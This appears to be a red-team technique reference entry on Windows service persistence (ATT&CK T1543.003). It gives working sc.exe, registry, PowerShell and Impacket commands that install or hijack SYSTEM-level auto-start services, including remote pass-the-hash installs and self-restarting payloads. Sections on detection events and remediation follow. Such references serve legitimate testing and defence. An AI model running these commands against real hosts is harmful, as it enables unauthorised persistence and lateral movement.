---
id: PERS-WINDOWS-SERVICE
title: "Windows Service Persistence"
category: persistence
attack: ["T1543.003"]
platforms: ["windows"]
tags: ["windows-service", "sc", "scm", "impacket", "lateral-movement"]
tools: ["sc.exe", "reg", "powershell", "impacket"]
risk: high
---
# Windows Service Persistence

> **ATT&CK:** T1543.003 · **Category:** Persistence · **Platforms:** windows · **OPSEC risk:** high

## Overview

Registering a new Windows service, or hijacking the binary path of an existing one, gives an operator a payload that auto-starts at boot and runs as LocalSystem under the Service Control Manager. It is a bread-and-butter admin-level persistence and lateral-movement primitive (Impacket/PsExec install services remotely), and SCM recovery actions can be configured so the payload self-heals after it exits or crashes. Creation needs SeCreateServicePrivilege (local admin); remote install needs admin over SMB/RPC.

## Commands

```bash
# Creates an auto-start service that launches the payload as SYSTEM at boot. The space after each '=' is required by sc.exe.
sc.exe create <SVCNAME> binPath= "C:\Windows\Temp\<PAYLOAD>.exe" start= auto DisplayName= "<DISPLAY>"
# Hijacks the binPath of an existing unused/disabled service instead of creating one, reusing a legitimate-looking service name to blend in.
sc.exe config <EXISTING_SVC> binPath= "cmd.exe /c C:\Windows\Temp\<PAYLOAD>.exe" && sc.exe start <EXISTING_SVC>
# Defines the service directly in the registry; Type/Start values can be added to control start mode without calling sc.exe.
reg add "HKLM\SYSTEM\CurrentControlSet\Services\<SVCNAME>" /v ImagePath /t REG_EXPAND_SZ /d "C:\Windows\Temp\<PAYLOAD>.exe" /f
# PowerShell equivalent of sc create, useful when living off PowerShell tooling.
New-Service -Name "<SVCNAME>" -BinaryPathName "C:\Windows\Temp\<PAYLOAD>.exe" -StartupType Automatic
# Remote service install over SMB/SVCCTL for lateral persistence; add -hashes <HASH> for pass-the-hash instead of a password.
impacket-services <DOMAIN>/<USER>:<PASS>@<TARGET> create -name <SVCNAME> -display "<DISPLAY>" -path "C:\Windows\Temp\<PAYLOAD>.exe"
# Configures SCM recovery so the service is automatically relaunched ~60s after it exits or crashes — self-healing persistence.
sc.exe failure <SVCNAME> reset= 0 actions= restart/60000
```

## Detection & OPSEC

service installation writes System event ID 7045 (a service was installed) on first install and Security 4697 when 'Audit Security System Extension' is enabled; service start failures surface as System 7000/7009/7034. Sysmon EID 13 captures writes under HKLM\SYSTEM\CurrentControlSet\Services and EID 1 shows the payload parented by services.exe (anomalous for an interpreter). 7045 is one of the most-hunted persistence signals, so services pointing at C:\Windows\Temp, user-profile or other user-writable paths, unsigned binaries, random/typo service names, or missing DisplayName are high-signal. Remote installs via Impacket/PsExec also drop the binary over ADMIN$ and create the service via SVCCTL, visible in SMB/RPC and EDR telemetry. Overall noisy and high-signal wherever logging is on.

## Remediation

Enable 'Audit Security System Extension' to log Security 4697 and forward System 7045 to a SIEM; alert on service binaries in user-writable paths, unsigned binaries, or command lines referencing cmd/powershell/rundll32. Baseline installed services with Autoruns/osquery (services table) and alert on deviations. Enforce least privilege so standard users lack SeCreateServicePrivilege, restrict lateral SMB/RPC and SCM access (host firewall, tiered admin, LAPS), and apply WDAC/AppLocker allowlisting so unauthorized payloads cannot execute regardless of launch point. Remove a rogue service with 'sc.exe stop <SVCNAME> && sc.exe delete <SVCNAME>' and deploy EDR with service-creation telemetry.

## References

- https://attack.mitre.org/techniques/T1543/003/
- https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/sc-create
- https://pentestlab.blog/2019/10/07/persistence-new-service/

